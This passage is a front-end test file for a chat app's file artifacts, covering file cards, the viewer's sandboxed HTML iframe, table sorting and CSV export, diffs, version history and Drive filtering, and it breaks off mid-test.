import { afterAll, afterEach, beforeAll, beforeEach, describe, expect, test } from "bun:test";
import { setupDom } from "@agenteschat/ui/testing/dom";

setupDom();

import type { ApiClient, Artifact } from "@agenteschat/client";
import {
  documentPreview,
  parsePatch,
  patchCounts,
  sideBySide,
  sortRows,
  toCsv,
} from "@agenteschat/client/lib/artifacts";
import {
  artifactPlace,
  daysLeft,
  driveSections,
  groupArtifacts,
  rangeOf,
  sortArtifacts,
} from "@agenteschat/client/lib/drive";
import { formatShortDate } from "@agenteschat/client/lib/format";
import { PAGE_CSP } from "@agenteschat/client/lib/isolated-page";
import { act, cleanup, fireEvent, render, within } from "@testing-library/react";
import { fileSaver } from "@/components/artifacts/fileSaver";
import { HTML_SANDBOX, HtmlFrame, withShim } from "@/components/artifacts/HtmlFrame";
import { setMermaidRenderer } from "@/components/artifacts/Mermaid";
import { Markdown, parseMarkdown } from "@/lib/markdown";
import { ATLAS_ID, createFakeApi, ENG_ID, ORG_ID, seedState } from "./fake-api";
import { hintOf, shownText } from "./hint";
import { renderApp, screen, settle, showIn } from "./render";

const saved: { url: string; name: string }[] = [];
const copied: string[] = [];
const realSave = fileSaver.save;
beforeAll(() => {
  setMermaidRenderer(
    async (_id, source) => `<svg xmlns="http://www.w3.org/2000/svg"><text>${source.length}</text></svg>`,
  );
  fileSaver.save = (url, name) => {
    saved.push({ url, name });
  };
  Object.defineProperty(navigator, "clipboard", {
    configurable: true,
    value: { writeText: async (v: string) => void copied.push(v) },
  });
});
afterAll(() => {
  setMermaidRenderer(null);
  fileSaver.save = realSave;
});
afterEach(() => {
  cleanup();
  saved.length = 0;
  copied.length = 0;
});

const click = (el: Element) => act(async () => fireEvent.click(el));
/** The viewer's ⋯, named after its file. */
const MORE = /^Mais ações/;
/** Opens a dropdown (Radix: keyboard) and picks an item. */
const pick = async (scope: HTMLElement, trigger: string | RegExp, item: string) => {
  const button = within(scope).getByRole("button", { name: trigger });
  button.focus();
  await act(async () => {
    fireEvent.keyDown(button, { key: "Enter" });
    fireEvent.keyUp(button, { key: "Enter" });
  });
  await act(() => new Promise((r) => setTimeout(r, 0)));
  await click(within(screen().getByRole("menu")).getByRole("menuitem", { name: item }));
};
/** A dropdown's items, by name (then closed again). */
const menuItems = async (scope: HTMLElement, trigger: string | RegExp) => {
  const button = within(scope).getByRole("button", { name: trigger });
  button.focus();
  await act(async () => {
    fireEvent.keyDown(button, { key: "Enter" });
    fireEvent.keyUp(button, { key: "Enter" });
  });
  await act(() => new Promise((r) => setTimeout(r, 0)));
  const names = within(screen().getByRole("menu"))
    .getAllByRole("menuitem")
    .map((m) => m.textContent);
  await act(async () => fireEvent.keyDown(screen().getByRole("menu"), { key: "Escape" }));
  await settle(2);
  return names;
};
const type = (el: Element, value: string) => act(async () => fireEvent.change(el, { target: { value } }));

/** The seeded mock artifacts, by kind. */
async function byKind(api: ApiClient) {
  const list = await api.artifacts.list(ORG_ID);
  const get = (kind: Artifact["kind"]) => list.find((a) => a.kind === kind) as Artifact;
  return {
    document: get("document"),
    table: get("table"),
    diff: get("diff"),
    diagram: get("diagram"),
    html: get("html"),
  };
}

/** Channel #eng with one agent message carrying every kind of artifact. */
async function openChannel(
  before?: (api: ApiClient, a: Awaited<ReturnType<typeof byKind>>) => Promise<void>,
  /** Mine, as a plain member. */
  permissions?: string[],
) {
  const state = seedState();
  if (permissions) Object.assign(state.me?.organizations[0] ?? {}, { role: "member", permissions });
  const api = createFakeApi(state);
  const a = await byKind(api);
  await before?.(api, a);
  state.messages.push({
    id: "m-art",
    channelId: ENG_ID,
    threadId: null,
    author: { type: "agent", id: ATLAS_ID },
    body: "Deixei os arquivos no Drive.",
    mentionedAgentIds: [],
    agentRunId: "r-art",
    meta: {
      artifacts: [
        { id: a.document.id, version: 2 },
        { id: a.table.id, version: 1 },
        { id: a.diff.id, version: 1 },
        { id: a.diagram.id, version: 1 },
        { id: a.html.id, version: 1 },
      ],
    },
    createdAt: new Date().toISOString(),
  });
  const r = await renderApp(`/org/${ORG_ID}/c/${ENG_ID}`, { api });
  await settle(8);
  return { ...r, api, a };
}

const card = (title: string) => {
  const open = screen().getByRole("button", { name: `Abrir ${title}` });
  return open.closest(".artifact-tile, .artifact-item") as HTMLElement;
};
const openCard = async (title: string) => {
  await click(screen().getByRole("button", { name: `Abrir ${title}` }));
  // The viewer loads on its first opening: on a busy machine that outlasts any fixed number of ticks.
  const dialog = await screen().findByRole("dialog", { name: title }, { timeout: 10_000 });
  await settle(6);
  return dialog;
};

describe("artifact cards in the chat", () => {
  test("one row per kind: its icon, its name and its kind and size, and nothing of what it holds", async () => {
    await openChannel();
    const said = (title: string) => {
      const row = card(title);
      expect(row.className).toBe("artifact-item");
      expect(row.querySelector(".artifact-item__name")?.textContent).toBe(title);
      expect(row.querySelector("table, iframe, img, canvas, pre")).toBeNull();
      return row.querySelector(".artifact-item__end")?.textContent;
    };
    // No versions to count, no "made by": the message says who.
    expect(said("Relatório de incidente: checkout")).toBe("Documento");
    expect(said("Pedidos mais comuns nos reviews")).toBe("Tabela · 4 linhas");
    expect(said("Corrige o checkout com carrinho vazio")).toMatch(/^2 arquivos · \+\d+ −\d+$/);
    expect(said("Organograma do time")).toBe("Diagrama");
    expect(said("Painel de erros da semana")).toBe("Página HTML");
    // A screen reader hears the kind as the button's description.
    const open = screen().getByRole("button", { name: "Abrir Organograma do time" });
    expect(document.getElementById(open.getAttribute("aria-describedby") ?? "")?.textContent).toBe("Diagrama");
  });
});

describe("a row's actions", () => {
  test("Download and More take the end's place; More has every action of the right click", async () => {
    await openChannel();
    const doc = card("Relatório de incidente: checkout");
    const acts = doc.querySelector(".artifact-item__acts") as HTMLElement;
    await click(within(acts).getByRole("button", { name: "Baixar" }));
    await settle(2);
    // A document downloads as Word (ADR 0200).
    expect(saved.at(-1)?.name).toMatch(/\.docx$/);
    const before = saved.length;
    // On a touch screen Download shows only here.
    await pick(acts, MORE, "Baixar");
    await settle(2);
    expect(saved).toHaveLength(before + 1);
    await pick(acts, MORE, "Copiar link interno");
    await settle(2);
    expect(copied.at(-1)).toContain("/drive");
  });
});

describe("a picture's tile", () => {
  test("a card with its file's facts shows the picture's small copy, kept by the browser and loaded as it nears the screen", async () => {
    const state = seedState();
    const api = createFakeApi(state);
    const shot = await api.artifacts.upload(ORG_ID, new File(["png"], "tela.png", { type: "image/png" }), {
      channelId: ENG_ID,
    });
    state.messages.push({
      id: "m-pic",
      channelId: ENG_ID,
      threadId: null,
      author: { type: "agent", id: ATLAS_ID },
      body: "A tela.",
      mentionedAgentIds: [],
      agentRunId: "r-pic",
      meta: {
        artifacts: [
          {
            id: shot.id,
            version: 1,
            title: "tela.png",
            name: "tela.png",
            contentType: "image/png",
            size: 3,
            width: 800,
            height: 600,
          },
        ],
      },
      createdAt: new Date().toISOString(),
    });
    await renderApp(`/org/${ORG_ID}/c/${ENG_ID}`, { api });
    await settle(8);
    const tile = card("tela.png");
    const img = tile.querySelector("img") as HTMLImageElement;
    expect(img.getAttribute("src")).toBe(`/api/app/organizations/${ORG_ID}/artifacts/${shot.id}/thumb?version=1&w=480`);
    expect(img.getAttribute("srcset")).toContain("w=960 960w");
    expect(img.getAttribute("sizes")).toBe("400px");
    expect(img.getAttribute("loading")).toBe("lazy");
    expect(tile.getAttribute("data-ratio")).toBe("true");
  });

  test("More has Copiar imagem: the picture goes on the clipboard as a PNG, and a toast says so", async () => {
    const written: Record<string, Blob | Promise<Blob>>[] = [];
    const g = globalThis as { ClipboardItem?: unknown };
    const had = g.ClipboardItem;
    g.ClipboardItem = class {
      constructor(items: Record<string, Blob | Promise<Blob>>) {
        written.push(items);
      }
    };
    Object.defineProperty(navigator, "clipboard", {
      configurable: true,
      value: { writeText: async (v: string) => void copied.push(v), write: async () => undefined },
    });
    try {
      const state = seedState();
      const api = createFakeApi(state);
      const shot = await api.artifacts.upload(ORG_ID, new File(["png"], "tela.png", { type: "image/png" }), {
        channelId: ENG_ID,
      });
      state.messages.push({
        id: "m-pic",
        channelId: ENG_ID,
        threadId: null,
        author: { type: "agent", id: ATLAS_ID },
        body: "A tela.",
        mentionedAgentIds: [],
        agentRunId: "r-pic",
        meta: { artifacts: [{ id: shot.id, version: 1 }] },
        createdAt: new Date().toISOString(),
      });
      await renderApp(`/org/${ORG_ID}/c/${ENG_ID}`, { api });
      await settle(8);
      const acts = card("tela.png").querySelector(".artifact-tile__acts") as HTMLElement;
      await pick(acts, MORE, "Copiar imagem");
      await settle(4);
      expect(Object.keys(written.at(-1) ?? {})).toEqual(["image/png"]);
      expect(screen().getByText("Imagem copiada.")).toBeTruthy();
    } finally {
      g.ClipboardItem = had;
      Object.defineProperty(navigator, "clipboard", {
        configurable: true,
        value: { writeText: async (v: string) => void copied.push(v) },
      });
    }
  });
});

describe("an HTML file", () => {
  test("its row runs nothing of the page; the viewer opens it as an agent's page", async () => {
    const state = seedState();
    const api = createFakeApi(state);
    // Past the text the server keeps with a file (40,000 characters): read from the download.
    const source = `<h1 id="hero">Painel de vendas</h1>${"<p>linha</p>".repeat(4000)}`;
    const page = await api.artifacts.upload(ORG_ID, new File([source], "painel.html", { type: "text/html" }), {
      channelId: ENG_ID,
    });
    state.messages.push({
      id: "m-page",
      channelId: ENG_ID,
      threadId: null,
      author: { type: "agent", id: ATLAS_ID },
      body: "O protótipo.",
      mentionedAgentIds: [],
      agentRunId: "r-page",
      meta: { artifacts: [{ id: page.id, version: 1 }] },
      createdAt: new Date().toISOString(),
    });
    await renderApp(`/org/${ORG_ID}/c/${ENG_ID}`, { api });
    await settle(8);
    expect(card("painel.html").querySelector("iframe")).toBeNull();

    // Opened, it runs as an agent's page does.
    const dialog = await openCard("painel.html");
    await settle(3);
    expect(within(dialog).queryByText("Sem prévia para este tipo de arquivo. Baixe para abrir.")).toBeNull();
    const frame = dialog.querySelector("iframe.artifact-html") as HTMLIFrameElement;
    expect(frame.getAttribute("sandbox")).toBe("allow-scripts allow-forms");
    expect(frame.getAttribute("sandbox")).not.toContain("allow-same-origin");
    expect(frame.getAttribute("src")).toMatch(/^(blob:|data:text\/html)/);
    expect(frame.getAttribute("title")).toBe("Página: painel.html");
    // The page is never inlined into our DOM.
    expect(document.getElementById("hero")).toBeNull();
  });
});

describe("a file card's right click (desktop app)", () => {
  test("who may delete it gets Mover para a lixeira, which asks first and sends it to the trash", async () => {
    const w = window as { __agentesDesktop?: unknown; __TAURI_INTERNALS__?: unknown };
    w.__agentesDesktop = { version: "0.6.0" };
    w.__TAURI_INTERNALS__ = { invoke: async (cmd: string) => (cmd === "this_mac" ? { orgs: [] } : {}) };
    try {
      const { api, a } = await openChannel();
      await act(async () =>
        fireEvent.contextMenu(card("Relatório de incidente: checkout"), { clientX: 40, clientY: 60 }),
      );
      await settle(2);
      const menu = screen().getByRole("menu");
      await click(within(menu).getByRole("menuitem", { name: "Mover para a lixeira" }));
      await settle(2);
      const confirm = screen().getByRole("dialog", {
        name: "Mover “Relatório de incidente: checkout” para a lixeira?",
      });
      await click(within(confirm).getByRole("button", { name: "Mover para a lixeira" }));
      await settle(4);
      expect((await api.artifacts.trash(ORG_ID)).map((x) => x.id)).toContain(a.document.id);
    } finally {
      delete w.__agentesDesktop;
      delete w.__TAURI_INTERNALS__;
    }
  });
});

describe("the opened picture's right click (desktop app)", () => {
  test("Copiar imagem puts the picture on the clipboard as a PNG, in its own size", async () => {
    const w = window as { __agentesDesktop?: unknown; __TAURI_INTERNALS__?: unknown };
    w.__agentesDesktop = { version: "0.6.0" };
    w.__TAURI_INTERNALS__ = { invoke: async (cmd: string) => (cmd === "this_mac" ? { orgs: [] } : {}) };
    const g = globalThis as { ClipboardItem?: unknown };
    const had = g.ClipboardItem;
    const written: Record<string, Promise<Blob>>[] = [];
    g.ClipboardItem = class {
      constructor(items: Record<string, Promise<Blob>>) {
        written.push(items);
      }
    };
    Object.defineProperty(navigator, "clipboard", {
      configurable: true,
      value: { writeText: async (v: string) => void copied.push(v), write: async () => undefined },
    });
    const sizes: number[][] = [];
    const toBlob = HTMLCanvasElement.prototype.toBlob;
    HTMLCanvasElement.prototype.toBlob = function (this: HTMLCanvasElement, done: BlobCallback, type?: string) {
      sizes.push([this.width, this.height]);
      done(new Blob(["drawn"], { type }));
    };
    try {
      const state = seedState();
      const api = createFakeApi(state);
      const shot = await api.artifacts.upload(ORG_ID, new File(["jpg"], "tela.jpg", { type: "image/jpeg" }), {
        channelId: ENG_ID,
      });
      state.messages.push({
        id: "m-pic",
        channelId: ENG_ID,
        threadId: null,
        author: { type: "agent", id: ATLAS_ID },
        body: "A tela.",
        mentionedAgentIds: [],
        agentRunId: "r-pic",
        meta: { artifacts: [{ id: shot.id, version: 1 }] },
        createdAt: new Date().toISOString(),
      });
      await renderApp(`/org/${ORG_ID}/c/${ENG_ID}`, { api });
      await settle(8);
      const dialog = await openCard("tela.jpg");
      await settle(4);
      const img = dialog.querySelector(".izoom__img") as HTMLImageElement;
      Object.defineProperty(img, "naturalWidth", { value: 640 });
      Object.defineProperty(img, "naturalHeight", { value: 360 });
      await act(async () => fireEvent.load(img));
      await act(async () => fireEvent.contextMenu(img, { clientX: 40, clientY: 60 }));
      await settle(2);
      await click(screen().getByRole("menuitem", { name: "Copiar imagem" }));
      await settle(4);
      expect((await written.at(-1)?.["image/png"])?.type).toBe("image/png");
      expect(sizes).toEqual([[640, 360]]);
      expect(screen().getByText("Imagem copiada.")).toBeTruthy();
    } finally {
      HTMLCanvasElement.prototype.toBlob = toBlob;
      g.ClipboardItem = had;
      Object.defineProperty(navigator, "clipboard", {
        configurable: true,
        value: { writeText: async (v: string) => void copied.push(v) },
      });
      delete w.__agentesDesktop;
      delete w.__TAURI_INTERNALS__;
    }
  });
});

describe("artifact viewer", () => {
  test("an uploaded text file (HTML, JSON, code): the head keeps Baixar and Compartilhar; its ⋯ has Copiar texto and Enviar nova versão", async () => {
    const api = createFakeApi(seedState());
    const page = '<h2 id="combo">Como funciona</h2>\n<p>Texto da matéria.</p>\n';
    const html = await api.artifacts.upload(ORG_ID, new File([page], "materia.html", { type: "text/html" }));
    const json = await api.artifacts.upload(
      ORG_ID,
      new File(['{"ok":true}'], "dados.json", { type: "application/json" }),
    );
    const bin = await api.artifacts.upload(ORG_ID, new File([new Uint8Array([1, 2, 3])], "dados.bin"));
    await renderApp(`/org/${ORG_ID}/drive?artifact=${html.id}`, { api });
    await settle(8);
    const dialog = screen().getByRole("dialog", { name: "materia.html" });
    // On the head's right what is used while looking, an icon with its name and a tooltip (a page has comments, ADR
    // 0208), then Compartilhar and the ⋯.
    const head = within(dialog.querySelector(".ac-details__actions") as HTMLElement).getAllByRole("button");
    expect(head.map((b) => [b.getAttribute("aria-label"), b.getAttribute("title")])).toEqual([
      ["Comentários", "Comentários"],
      ["Baixar", "Baixar"],
      [null, null],
      ["Mais ações: materia.html", "Mais ações"],
    ]);
    // The rest is in the ⋯, this view's own entries before Ver versões and the trash.
    expect(await menuItems(dialog, MORE)).toEqual([
      "Copiar link interno",
      "Copiar texto",
      "Enviar nova versão",
      "Ver versões",
      "Mover para a lixeira",
    ]);
    await pick(dialog, MORE, "Copiar texto");
    await settle(2);
    expect(copied.at(-1)).toBe(page);
    cleanup();
    await renderApp(`/org/${ORG_ID}/drive?artifact=${json.id}`, { api });
    await settle(8);
    await pick(screen().getByRole("dialog", { name: "dados.json" }), MORE, "Copiar texto");
    await settle(2);
    expect(copied.at(-1)).toBe('{"ok":true}');
    cleanup();
    // A file with no text to show has none to copy: a card with its name, why there is nothing to see, and Baixar.
    await renderApp(`/org/${ORG_ID}/drive?artifact=${bin.id}`, { api });
    await settle(8);
    const binDialog = screen().getByRole("dialog", { name: "dados.bin" });
    expect(await menuItems(binDialog, MORE)).not.toContain("Copiar texto");
    const none = binDialog.querySelector(".file-none") as HTMLElement;
    expect(none.querySelector(".file-none__name")?.textContent).toBe("dados.bin");
    expect(none.querySelector(".file-none__meta")?.textContent).toStartWith("BIN · ");
    await click(within(none).getByRole("button", { name: "Baixar" }));
    expect(saved.at(-1)?.name).toBe("dados.bin");
  });

  test("table: sticky header, sort and Baixar CSV", async () => {
    const { a } = await openChannel();
    const dialog = await openCard("Pedidos mais comuns nos reviews");
    // A table has no one text to copy.
    expect(await menuItems(dialog, MORE)).not.toContain("Copiar texto");
    const firstColumn = () =>
      within(dialog)
        .getAllByRole("row")
        .slice(1)
        .map((r) => r.querySelector("td")?.textContent);
    expect(firstColumn()).toEqual(["Modo offline", "Exportar em PDF", "Tema escuro", "Login com Google"]);
    await click(within(dialog).getByRole("button", { name: "Ordenar por Menções" }));
    expect(firstColumn()).toEqual(["Login com Google", "Tema escuro", "Exportar em PDF", "Modo offline"]);
    expect(
      within(dialog)
        .getByRole("columnheader", { name: /Menções/ })
        .getAttribute("aria-sort"),
    ).toBe("ascending");
    await click(within(dialog).getByRole("button", { name: "Ordenar por Menções" }));
    expect(firstColumn()[0]).toBe("Modo offline");
    await click(within(dialog).getByRole("button", { name: "Ordenar por Pedido" }));
    expect(firstColumn()[0]).toBe("Exportar em PDF");
    await pick(dialog, "Baixar", "Planilha (.csv)");
    expect(saved[0]?.name).toBe("pedidos-mais-comuns-nos-reviews.csv");
    // The server converts (`GET …/artifacts/{id}/file?format=csv`).
    expect(saved[0]?.url).toBe(`/api/app/organizations/${ORG_ID}/artifacts/${a.table.id}/file?version=1&format=csv`);
  });

  test("diff: unified and side by side, per file, neutral style", async () => {
    await openChannel();
    const dialog = await openCard("Corrige o checkout com carrinho vazio");
    const file = within(dialog).getByRole("region", { name: "Alterações em api/checkout.ts" });
    expect(within(dialog).getByRole("region", { name: "Alterações em api/checkout.test.ts" })).toBeTruthy();
    expect(file.querySelector('[data-mode="unified"]')).not.toBeNull();
    expect(file.querySelectorAll(".ac-diff__line--add")).toHaveLength(4);
    expect(file.querySelectorAll(".ac-diff__line--del")).toHaveLength(1);
    expect(file.textContent).toContain("Adicionado: ");
    // No green or red: only the neutral diff classes.
    expect(dialog.innerHTML).not.toMatch(/\b(green|red)\b|#0f0|#f00/i);
    await click(within(dialog).getByRole("radio", { name: "Lado a lado" }));
    expect(within(dialog).getByRole("radio", { name: "Lado a lado" }).getAttribute("aria-checked")).toBe("true");
    const split = file.querySelector('[data-mode="split"]') as HTMLElement;
    const changed = Array.from(split.querySelectorAll(".artifact-split__row")).find((r) =>
      r.textContent?.includes("const total"),
    );
    // The removed line sits next to the first added line.
    expect(changed?.children[0]?.className).toContain("ac-diff__line--del");
    expect(changed?.children[1]?.className).toContain("ac-diff__line--add");
  });

  test("diagram: drawn as an image, in the same card as a Markdown fence", async () => {
    await openChannel();
    const dialog = await openCard("Organograma do time");
    await settle(3);
    // The viewer now uses the ```mermaid fence card, so the drawing sits in its preview (and waits for a press where the
    // frame shares the page's thread). The fake renderer here runs apart, so it's drawn.
    const img = dialog.querySelector(".code-card__preview img") as HTMLImageElement | null;
    expect(img?.getAttribute("src")?.startsWith("data:image/svg+xml")).toBe(true);
  });

  test("html: only in a sandboxed iframe, with scripts and forms and never allow-same-origin", async () => {
    await openChannel();
    const dialog = await openCard("Painel de erros da semana");
    await settle(3);
    const frame = dialog.querySelector("iframe") as HTMLIFrameElement;
    expect(frame).not.toBeNull();
    expect(frame.getAttribute("sandbox")).toBe("allow-scripts allow-forms");
    expect(HTML_SANDBOX).toBe("allow-scripts allow-forms");
    expect(frame.getAttribute("sandbox")).not.toContain("allow-same-origin");
    expect(frame.hasAttribute("srcdoc")).toBe(false);
    expect(frame.getAttribute("src")).toMatch(/^(blob:|data:text\/html)/);
    expect(frame.hasAttribute("loading")).toBe(false);
    expect(frame.hasAttribute("scrolling")).toBe(false);
    expect(frame.getAttribute("title")).toBe("Página: Painel de erros da semana");
    // The page is never inlined into our DOM.
    expect(document.body.innerHTML).not.toContain("Erros da semana</h1>");
    expect(document.querySelectorAll("script").length).toBe(0);
  });
});

describe("versions and editing", () => {
  // Who may make files edits a table as a spreadsheet; the others in place.
  const NO_UPLOADS = ["read"];
  test("switch versions, see who changed what and the note", async () => {
    // A second version of the table after the message named its first: the card opens the newest all the same.
    await openChannel(
      (api, a) =>
        api.artifacts
          .update(ORG_ID, a.table.id, {
            content: {
              kind: "table",
              columns: ["Pedido", "Menções", "Nota média"],
              rows: [["Modo offline", "38", "2,6"]],
            },
            note: "Acrescentei as menções desta semana.",
            baseVersion: 1,
          })
          .then(() => undefined),
      NO_UPLOADS,
    );
    const dialog = await openCard("Pedidos mais comuns nos reviews");
    expect(within(dialog).queryByRole("button", { name: "Ver a mais recente" })).toBeNull();
    expect(await menuItems(dialog, MORE)).toContain("Editar");
    // The versions open from the ⋯, as the right column.
    expect(within(dialog).queryByRole("navigation", { name: "Versões" })).toBeNull();
    await pick(dialog, MORE, "Ver versões");
    await settle(2);
    const history = within(dialog).getByRole("navigation", { name: "Versões" });
    // Its list (Fechar as versões on its top is not one of them).
    expect(within(history).getByRole("button", { name: "Fechar as versões" })).toBeTruthy();
    const items = within(history)
      .getAllByRole("listitem")
      .map((li) => within(li).getByRole("button"));
    expect(items).toHaveLength(2);
    expect(items[0]?.textContent).toContain("v2");
    expect(items[0]?.textContent).toContain("Atual");
    expect(items[0]?.textContent).toContain("Acrescentei as menções desta semana.");
    expect(items[0]?.getAttribute("aria-current")).toBe("true");
    expect(items[1]?.textContent).toContain("Sem nota");
    await click(items[1] as HTMLElement);
    await settle(4);
    // An old version: its number in the line under the name, the way back beside it, and read-only.
    const old = screen().getByRole("dialog", { name: "Pedidos mais comuns nos reviews" });
    expect(old.querySelector(".artifact-sheet__byline")?.textContent).toContain("v1");
    expect(await menuItems(old, MORE)).not.toContain("Editar");
    await click(within(old).getByRole("button", { name: "Ver a mais recente" }));
    await settle(4);
    const latest = screen().getByRole("dialog", { name: "Pedidos mais comuns nos reviews" });
    expect(within(latest).queryByRole("button", { name: "Ver a mais recente" })).toBeNull();
    expect(await menuItems(latest, MORE)).toContain("Editar");
  });

  test("a stale edit (someone saved first) is explained, not lost silently", async () => {
    const { api, a } = await openChannel(undefined, NO_UPLOADS);
    const dialog = await openCard("Pedidos mais comuns nos reviews");
    await pick(dialog, MORE, "Editar");
    await api.artifacts.update(ORG_ID, a.table.id, {
      content: { kind: "table", columns: ["Pedido", "Menções", "Nota média"], rows: [["Modo offline", "40", "2,6"]] },
      baseVersion: 1,
    });
    await type(within(dialog).getByLabelText("Menções, linha 1"), "33");
    await click(within(dialog).getByRole("button", { name: "Salvar nova versão" }));
    await settle(4);
    expect(dialog.textContent).toContain("Alguém salvou uma versão nova enquanto você editava.");
  });

  test("editing a table: change a cell, add a row", async () => {
    const { api, a } = await openChannel(undefined, NO_UPLOADS);
    const dialog = await openCard("Pedidos mais comuns nos reviews");
    await pick(dialog, MORE, "Editar");
    await type(within(dialog).getByLabelText("Menções, linha 1"), "33");
    await click(within(dialog).getByRole("button", { name: "Adicionar linha" }));
    await type(within(dialog).getByLabelText("Pedido, linha 5"), "Widget");
    await click(within(dialog).getByRole("button", { name: "Remover linha 4" }));
    await click(within(dialog).getByRole("button", { name: "Salvar nova versão" }));
    await settle(6);
    const latest = await api.artifacts.get(ORG_ID, a.table.id);
    expect(latest.version).toBe(2);
    expect(latest.content).toMatchObject({
      kind: "table",
      rows: [
        ["Modo offline", "33", "2,6"],
        ["Exportar em PDF", "18", "3,1"],
        ["Tema escuro", "12", "4,0"],
        ["Widget", "", ""],
      ],
    });
  });

  test("agents' diffs, diagrams and pages can't be edited in place", async () => {
    await openChannel();
    const dialog = await openCard("Corrige o checkout com carrinho vazio");
    expect(await menuItems(dialog, MORE)).not.toContain("Editar");
  });

  test("artifact.updated refreshes what is open", async () => {
    const r = await openChannel();
    const socket = r.sockets.last();
    await act(async () => socket.open());
    await settle(2);
    const dialog = await openCard("Pedidos mais comuns nos reviews");
    await pick(dialog, MORE, "Ver versões");
    await settle(2);
    expect(within(within(dialog).getByRole("navigation", { name: "Versões" })).getAllByRole("listitem")).toHaveLength(
      1,
    );
    const updated = await r.api.artifacts.update(ORG_ID, r.a.table.id, {
      content: { kind: "table", columns: ["Pedido"], rows: [["Novo"]] },
      note: "Refiz",
      baseVersion: 1,
    });
    await act(async () =>
      socket.push({
        type: "event",
        channelId: ENG_ID,
        event: { type: "artifact.updated", channelId: ENG_ID, artifact: updated },
      }),
    );
    await settle(6);
    const history = within(screen().getByRole("dialog")).getByRole("navigation", { name: "Versões" });
    expect(within(history).getAllByRole("listitem")).toHaveLength(2);
    expect(screen().getByRole("dialog").textContent).toContain("Novo");
  });
});

describe("Drive", () => {
  const goDrive = async (options: { seed?: boolean; path?: string; api?: ApiClient } = {}) => {
    const state = seedState();
    const api = options.api ?? createFakeApi(state, { seed: options.seed ?? true });
    const r = await renderApp(`/org/${ORG_ID}/drive${options.path ?? ""}`, { api });
    await settle(8);
    return { ...r, api, state };
  };
  /** The items' titles, in the order shown (cards or rows). */
  const names = () => Array.from(document.querySelectorAll(".drive-hit")).map((b) => b.textContent);
  const card = (title: string) => screen().getByRole("button", { name: title });
  const keyDown = (key: string, init: Record<string, unknown> = {}) =>
    act(async () => fireEvent.keyDown(document.body, { key, ...init }));
  beforeEach(() => localStorage.removeItem("agentes.drive.view"));

  const pressEscape = () =>
    act(async () => fireEvent.keyDown(document.activeElement ?? document.body, { key: "Escape" }));
  /** Opens the bar's filter menu (Radix: keyboard) by its button's name ("Filtro"), and gives the menu. */
  const filterMenu = async (button = "Filtro") => {
    const trigger = screen().getByRole("button", { name: button });
    trigger.focus();
    await act(async () => {
      fireEvent.keyDown(trigger, { key: "Enter" });
      fireEvent.keyUp(trigger, { key: "Enter" });
    });
    await act(() => new Promise((r) => setTimeout(r, 0)));
    return screen().getByRole("menu");
  };
  /** Ticks one item of the filter menu and closes it. */
  const filterBy = async (name: string | RegExp, button = "Filtro") => {
    await click(within(await filterMenu(button)).getByRole("menuitemcheckbox", { name }));
    await pressEscape();
    await settle(4);
  };
  /** Opens "Exibição" (grid or list, groups, order) and gives it. */
  const display = async () => {
    await click(screen().getByRole("button", { name: /^Exibição: / }));
    return screen().getByRole("dialog", { name: "Exibição" });
  };
  /** Picks one option of a row of "Exibição" ("Agrupar por", "Ordenar por"). */
  const choose = async (row: string, option: string) => {
    await click(
      within(within(await display()).getByRole("radiogroup", { name: row })).getByRole("radio", { name: option }),
    );
    await pressEscape();
    await settle(2);
  };

  test("lists everything, newest update first; search and Tipo narrow it", async () => {
    await goDrive();
    expect(screen().getByRole("heading", { level: 1, name: "Drive" })).toBeTruthy();
    // Grid by default, grouped by date.
    expect(document.querySelector(".drive-grid")).not.toBeNull();
    expect(names()).toEqual([
      "Painel de erros da semana",
      "Organograma do time",
      "Corrige o checkout com carrinho vazio",
      "Pedidos mais comuns nos reviews",
      "Relatório de incidente: checkout",
    ]);
    await type(screen().getByRole("searchbox", { name: "Buscar arquivos" }), "pedidos");
    await settle(4);
    expect(names()).toEqual(["Pedidos mais comuns nos reviews"]);
    expect(screen().getByText("1 item")).toBeTruthy();
    await type(screen().getByRole("searchbox", { name: "Buscar arquivos" }), "");
    await settle(4);

    // Tipo: a part of the Filtro's menu, never a row of its own; each kind with its icon and how many there are.
    expect(screen().queryByRole("group", { name: "Tipos" })).toBeNull();
    const menu = await filterMenu();
    const diffs = within(menu).getByRole("menuitemcheckbox", { name: /^Alterações de código/ });
    expect(diffs.querySelector("svg")).not.toBeNull();
    expect(diffs.querySelector(".ac-menu__hint")?.textContent).toBe("1");
    await click(diffs);
    await settle(4);
    expect(diffs.getAttribute("aria-checked")).toBe("true");
    expect(names()).toEqual(["Corrige o checkout com carrinho vazio"]);
    // Two kinds: either of them, the menu open between them; each in use is a chip.
    await click(within(menu).getByRole("menuitemcheckbox", { name: /^Diagramas/ }));
    await pressEscape();
    await settle(4);
    expect(names()).toEqual(["Organograma do time", "Corrige o checkout com carrinho vazio"]);
    expect(screen().getByRole("button", { name: "Tipo: Alterações de código" })).toBeTruthy();
    expect(screen().getByRole("button", { name: "Tipo: Diagramas" })).toBeTruthy();

    // Nothing matches → explained, with a way out that also clears the search.
    await type(screen().getByRole("searchbox", { name: "Buscar arquivos" }), "nada disso");
    await settle(4);
    expect(screen().getByText("Nenhum arquivo com esses filtros.")).toBeTruthy();
    // The empty state's "Limpar filtros" clears the search and every filter.
    const empty = screen().getByText("Nenhum arquivo com esses filtros.").closest(".ac-empty") as HTMLElement;
    await click(within(empty).getByRole("button", { name: "Limpar filtros" }));
    await settle(4);
    expect(names()).toHaveLength(5);
  });

  test("past 100 files: Carregar mais brings the next ones, and Tipo counts every file", async () => {
    const api = createFakeApi(seedState(), { seed: true });
    for (let i = 1; i <= 100; i++)
      await api.artifacts.create(ORG_ID, { title: `Nota ${i}`, content: { kind: "document", markdown: "x" } });
    const documents = (await api.artifacts.page(ORG_ID)).counts?.document ?? 0;
    expect(documents).toBeGreaterThan(100);
    await goDrive({ api });
    expect(names()).toHaveLength(100);
    const docs = within(await filterMenu()).getByRole("menuitemcheckbox", { name: /^Documentos/ });
    expect(docs.querySelector(".ac-menu__hint")?.textContent).toBe(String(documents));
    await pressEscape();
    await click(screen().getByRole("button", { name: "Carregar mais" }));
    await settle(6);
    expect(names()).toHaveLength(105);
    expect(screen().queryByRole("button", { name: "Carregar mais" })).toBeNull();
  });

  test("who made it: agents or people, one at a time, its chip's × takes it off", async () => {
    await goDrive();
    const menu = await filterMenu();
    await click(within(menu).getByRole("menuitemcheckbox", { name: "Pessoas" }));
    await settle(4);
    expect(names()).toEqual([]);
    expect(screen().getByText("Nenhum arquivo com esses filtros.")).toBeTruthy();
    await click(within(menu).getByRole("menuitemcheckbox", { name: "Agentes" }));
    await settle(4);
